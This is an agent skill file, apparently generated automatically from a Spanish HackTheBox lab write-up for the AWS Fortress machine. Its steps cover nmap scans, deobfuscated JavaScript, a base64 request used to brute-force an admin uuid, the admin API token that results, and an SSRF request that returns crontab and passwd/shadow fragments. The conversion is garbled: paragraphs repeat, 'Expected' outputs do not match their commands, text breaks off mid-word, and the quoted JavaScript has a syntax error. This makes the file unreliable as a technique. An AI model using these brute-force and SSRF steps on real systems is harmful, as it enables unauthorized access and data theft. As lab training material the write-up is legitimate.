---
id: challenge-aws-fortress-hackthebox-a5958a
name: AWS Fortress HackTheBox
description: Info: Veremos que hay varios puertos abiertos, entre ellos nos llama la atencion el puerto 80, WinRM, Kerberos, entre otros, si accedemos al 80 directamente desde la IP, veremos que nos esta intentando realizar una resolucion DNS al dominio jobs.amzcorp.local, por lo que vamos añadirlo a nuestro archivo hosts. Lo guardamos y si probamos a entrar de nuevo... Info:
category: misc
triggers: [aws fortress hackthebox, encoding, ctf 11, aws, fortress, hackthebox]
tools: [nmap, burpsuite, sqlmap, curl, wget, netcat, python, pwntools, gdb, strings, file, binwalk, john, openssl, radare2]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-182fec389596
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [ghidra]
---
# AWS Fortress HackTheBox

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-182fec389596.json` (`TECH-84755EA000417619`)
**Source validation:** `imported`

## When to use

- AWS Fortress HackTheBox
- encoding
- CTF 11

## Steps

### 1. Escaneo de puertos

Info: Veremos que hay varios puertos abiertos, entre ellos nos llama la atencion el puerto 80, WinRM, Kerberos, entre otros, si accedemos al 80 directamente desde la IP, veremos que nos esta intentando realizar una resolucion DNS al dominio jobs.amzcorp.local, por lo que vamos añadirlo a nuestro archivo hosts. Lo guardamos y si probamos a entrar de nuevo... Info:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn
```

**Expected:** Starting Nmap 7.95 ( https://nmap.org ) at 2025-12-25 12:47 CET Nmap scan report for {target_ip} Host is up (0.040s latency). PORT STATE SERVICE VERSION 53/tcp open domain Simple DNS Plus 80/tcp open http Apache httpd 2.4.52 ((Win64)) | http-methods: |_ Potentially risky methods: TRACE |_http-title: Site doesn't have a title (text/html). |_http-server-header: Apache/2.4.52 (Win64) 88/tcp open kerberos-sec Microsoft Windows Kerberos (server time: 2025-12-25 11:48:16Z) 135/tcp open msrpc Microsoft

### 2. Escaneo de puertos (command 2)

Info: Veremos que hay varios puertos abiertos, entre ellos nos llama la atencion el puerto 80, WinRM, Kerberos, entre otros, si accedemos al 80 directamente desde la IP, veremos que nos esta intentando realizar una resolucion DNS al dominio jobs.amzcorp.local, por lo que vamos añadirlo a nuestro archivo hosts. Lo guardamos y si probamos a entrar de nuevo... Info:

```bash
nmap -sCV -p
```

**Expected:** Starting Nmap 7.95 ( https://nmap.org ) at 2025-12-25 12:47 CET Nmap scan report for {target_ip} Host is up (0.040s latency). PORT STATE SERVICE VERSION 53/tcp open domain Simple DNS Plus 80/tcp open http Apache httpd 2.4.52 ((Win64)) | http-methods: |_ Potentially risky methods: TRACE |_http-title: Site doesn't have a title (text/html). |_http-server-header: Apache/2.4.52 (Win64) 88/tcp open kerberos-sec Microsoft Windows Kerberos (server time: 2025-12-25 11:48:16Z) 135/tcp open msrpc Microsoft

### 3. Escaneo de puertos (command 3)

Info: Veremos que hay varios puertos abiertos, entre ellos nos llama la atencion el puerto 80, WinRM, Kerberos, entre otros, si accedemos al 80 directamente desde la IP, veremos que nos esta intentando realizar una resolucion DNS al dominio jobs.amzcorp.local, por lo que vamos añadirlo a nuestro archivo hosts. Lo guardamos y si probamos a entrar de nuevo... Info:

```bash
nano /etc/hosts

#Dentro del nano
           jobs.amzcorp.local
```

**Expected:** Starting Nmap 7.95 ( https://nmap.org ) at 2025-12-25 12:47 CET Nmap scan report for {target_ip} Host is up (0.040s latency). PORT STATE SERVICE VERSION 53/tcp open domain Simple DNS Plus 80/tcp open http Apache httpd 2.4.52 ((Win64)) | http-methods: |_ Potentially risky methods: TRACE |_http-title: Site doesn't have a title (text/html). |_http-server-header: Apache/2.4.52 (Win64) 88/tcp open kerberos-sec Microsoft Windows Kerberos (server time: 2025-12-25 11:48:16Z) 135/tcp open msrpc Microsoft

### 4. Early Access

Veremos un login aparentemente normal, pero podremos registrar una cuenta, una vez que hayamos creado una cuenta en AWS, vamos a iniciar sesion con la misma, hecho esto veremos lo siguiente: Vemos una dashboard normal, pero si inspeccionamos el codigo veremos la siguiente linea: Hay un script bastante interesante en el que si entramos veremos lo siguiente: Vemos que es el unico codigo que esta ofuscado lo cual llama bastante la atencion, vamos a utilizar una pagina llamada de4js. URL = Pagina de Documented artifact:

**Expected:** "use strict"; const d = document; d.addEventListener("DOMContentLoaded", function (event) { const swalWithBootstrapButtons = Swal.mixin({ customClass: { confirmButton: 'btn btn-primary me-3', cancelButton: 'btn btn-gray' }, buttonsStyling: false }); var themeSettingsEl = document.getElementById('theme-settings'); var themeSettingsExpandEl = document.getElementById('theme-settings-expand'); if (themeSettingsEl) { var themeSettingsCollapse = new bootstrap.Collapse(themeSettingsEl, { show: true, to

### 5. Early Access (command 2)

Veremos un login aparentemente normal, pero podremos registrar una cuenta, una vez que hayamos creado una cuenta en AWS, vamos a iniciar sesion con la misma, hecho esto veremos lo siguiente: Vemos una dashboard normal, pero si inspeccionamos el codigo veremos la siguiente linea: Hay un script bastante interesante en el que si entramos veremos lo siguiente: Vemos que es el unico codigo que esta ofuscado lo cual llama bastante la atencion, vamos a utilizar una pagina llamada de4js. URL = Pagina de

```bash
// FUNCION GENERAR TOKEN

function GenerateToken() {
    var generate_token = document.getElementById('generate_token');
    var api_token = document.getElementById('api_token');
    var output = document.getElementById('output');
    output.innerHTML = '';
    if (username.value == "") {
        output.innerHTML = "Username value cannot be empty!";
        setTimeout(() => {
            document.getElementById('closeAlert');
        }, 2000);
        return;
    }
    xhr.open('POST', '/api/v4/tokens/generate_token');
    xhr.responseType = 'json';
    xhr.onload = function (e) {
        if (this.status == 200) {
            api_token.append(this.response['token']);
        }
    };
    data = {
        "generate_token": generate_token
    }
    xhr.send(data);
}

// FUNCION OBTENER TOKEN

function GetToken() {
    var uuid = document.getElementById('uuid');
    var username = document.getElementById('username');
    var api_token = document.getElementById('api_token');
    var output = document.getElementById('output');
    output.innerHTML = '';
    if (username.value == "") {
        output.innerHTML = "Username value cannot be empty!";
        setTimeout(() => {
            document.getElementById('closeAlert');
        }, 2000);
        return;
    }
    xhr.open('POST', '/api/v4/tokens/get');
    xhr.responseType = 'json';
    xhr.onload = function (e) {
        if (this.status == 200) {
            api_token.append(this.response['token']);
        }
    };
    data = btoa('{"get_token": "True", "uuid":' + uuid ',"username":' + username + '}');
    xhr.send({
        "data": data
    });
}
```

**Expected:** "use strict"; const d = document; d.addEventListener("DOMContentLoaded", function (event) { const swalWithBootstrapButtons = Swal.mixin({ customClass: { confirmButton: 'btn btn-primary me-3', cancelButton: 'btn btn-gray' }, buttonsStyling: false }); var themeSettingsEl = document.getElementById('theme-settings'); var themeSettingsExpandEl = document.getElementById('theme-settings-expand'); if (themeSettingsEl) { var themeSettingsCollapse = new bootstrap.Collapse(themeSettingsEl, { show: true, to

### 6. Bruteforce "uuid" (admin)

Vamos a probar que nos da si enviamos uno de forma erronea para montar nuestro script de forma correcta. Info: Ahora esto que esta codificado en Base64 se lo pasamos como Data ya que es como observamos en la funcion. Info: Sabiendo esto vamos a crear el siguiente script: bruteUUID.py Ahora vamos a ejecutarlo de esta forma: Info: Despues de un rato veremos que ha funcionado el admin es el uuid numero 955 y con ello nos muestra toda la informacion incuyendo la primera flag. Early Access (Flag)

```bash
echo '{"get_token": "True", "uuid": "1", "username": "admin"}' | base64
```

**Expected:** [+] uuid: 955 { "flag": "<REDACTED_FLAG>", "token": "98d7f87065c5242ef5d3f6973720293ec58e434281e8195bef26354a6f0e931a1fd50a72ebfc8ead820cb38daca218d771d381259fd5d1a050b6620d1066022a", "username": "admin", "uuid": "955" }

### 7. Bruteforce "uuid" (admin) (command 2)

Vamos a probar que nos da si enviamos uno de forma erronea para montar nuestro script de forma correcta. Info: Ahora esto que esta codificado en Base64 se lo pasamos como Data ya que es como observamos en la funcion. Info: Sabiendo esto vamos a crear el siguiente script: bruteUUID.py Ahora vamos a ejecutarlo de esta forma: Info: Despues de un rato veremos que ha funcionado el admin es el uuid numero 955 y con ello nos muestra toda la informacion incuyendo la primera flag. Early Access (Flag) Documented artifact: eyJnZXRfdG9rZW4iOiAiVHJ1ZSIsICJ1dWlkIjogIjEiLCAidXNlcm5hbWUiOiAiYWRtaW4ifQ==

**Expected:** [+] uuid: 955 { "flag": "<REDACTED_FLAG>", "token": "98d7f87065c5242ef5d3f6973720293ec58e434281e8195bef26354a6f0e931a1fd50a72ebfc8ead820cb38daca218d771d381259fd5d1a050b6620d1066022a", "username": "admin", "uuid": "955" }

### 8. Bruteforce "uuid" (admin) (command 3)

Vamos a probar que nos da si enviamos uno de forma erronea para montar nuestro script de forma correcta. Info: Ahora esto que esta codificado en Base64 se lo pasamos como Data ya que es como observamos en la funcion. Info: Sabiendo esto vamos a crear el siguiente script: bruteUUID.py Ahora vamos a ejecutarlo de esta forma: Info: Despues de un rato veremos que ha funcionado el admin es el uuid numero 955 y con ello nos muestra toda la informacion incuyendo la primera flag. Early Access (Flag)

```bash
curl -s -X POST "http://jobs.amzcorp.local/api/v4/tokens/get" -H "Content-Type: application/json" -H "Cookie: session=" -d '{"data":"eyJnZXRfdG9rZW4iOiAiVHJ1ZSIsICJ1dWlkIjogIjEiLCAidXNlcm5hbWUiOiAiYWRtaW4ifQ=="}'
```

**Expected:** [+] uuid: 955 { "flag": "<REDACTED_FLAG>", "token": "98d7f87065c5242ef5d3f6973720293ec58e434281e8195bef26354a6f0e931a1fd50a72ebfc8ead820cb38daca218d771d381259fd5d1a050b6620d1066022a", "username": "admin", "uuid": "955" }

### 9. Inspector

Con ese TOKEN que obtuvimos no podemos intercambiarlo por la sesion que tenemos actualmente ya que no funciona de esa forma, por lo que tendremos que ver otra forma en la que poder utilizarlo. Si observamos el estado de los subdominios veremos varios interesantes. Info: Nos revela varios subdominios los cuales vamos añadir en nuestro archivo hosts. Lo guardamos y si probamos a ir a cada una de ellas, veremos lo siguiente: cloud.amzcorp.local inventory.amzcorp.local workflow.amzcorp.local Esas pa

```bash
curl -s "http://jobs.amzcorp.local/api/v4/status" | jq
```

### 10. Inspector (command 2)

Con ese TOKEN que obtuvimos no podemos intercambiarlo por la sesion que tenemos actualmente ya que no funciona de esa forma, por lo que tendremos que ver otra forma en la que poder utilizarlo. Si observamos el estado de los subdominios veremos varios interesantes. Info: Nos revela varios subdominios los cuales vamos añadir en nuestro archivo hosts. Lo guardamos y si probamos a ir a cada una de ellas, veremos lo siguiente: cloud.amzcorp.local inventory.amzcorp.local workflow.amzcorp.local Esas pa Documented artifact: { "site_status": [ { "site": "amzcorp.local", "status": "OK" }, { "site": "jobs.amzcorp.local", "status": "OK" }, { "site": "services.amzcorp.local", "status": "OK" }, { "site": "cloud.amzcorp.local", "status": "OK" }, { "site": "inventory.amzcorp.local", "status": "OK" }, { "site": "workflow.amzcorp.local", "status": "OK" }, { "site": "company-support.amzcorp.local", "status": "OK" } ] }

### 11. Inspector (command 3)

Con ese TOKEN que obtuvimos no podemos intercambiarlo por la sesion que tenemos actualmente ya que no funciona de esa forma, por lo que tendremos que ver otra forma en la que poder utilizarlo. Si observamos el estado de los subdominios veremos varios interesantes. Info: Nos revela varios subdominios los cuales vamos añadir en nuestro archivo hosts. Lo guardamos y si probamos a ir a cada una de ellas, veremos lo siguiente: cloud.amzcorp.local inventory.amzcorp.local workflow.amzcorp.local Esas pa

```bash
nano /etc/hosts

#Dentro del nano
             jobs.amzcorp.local amzcorp.local services.amzcorp.local cloud.amzcorp.local inventory.amzcorp.local workflow.amzcorp.local company-support.amzcorp.local
```

### 12. SSRF mediante API "status"

Despues de un rato haciendo pruebas, vemos lo siguiente: Info: Vemos que con esa construccion de peticion nos pone que requiere de un TOKEN, por lo que vamos a utilizar el de admin de esta forma: Visualizaremos excesiba informacion, esto quiere decir que esta funcionando, pero es inviable visualizar tanta informacion de esta forma, por lo que vamos a filtrarla: Hecho esto si leemos dicho archivo veremos tambien mucha informacion, pero en este caso mas filtrada y de mejor forma. Despues de una la

```bash
curl -X POST "http://jobs.amzcorp.local/api/v4/status" \
  -H "Content-Type: application/json" \
  -d '{"url":"http://logs.amzcorp.local"}' | jq
```

**Expected:** # Unlike any other crontab you don't have to run the `crontab' lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin list:*:18906:0:99999:7:::

## Placeholders to review

`FUNCION`, `GENERAR`, `TOKEN`, `POST`, `OBTENER`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
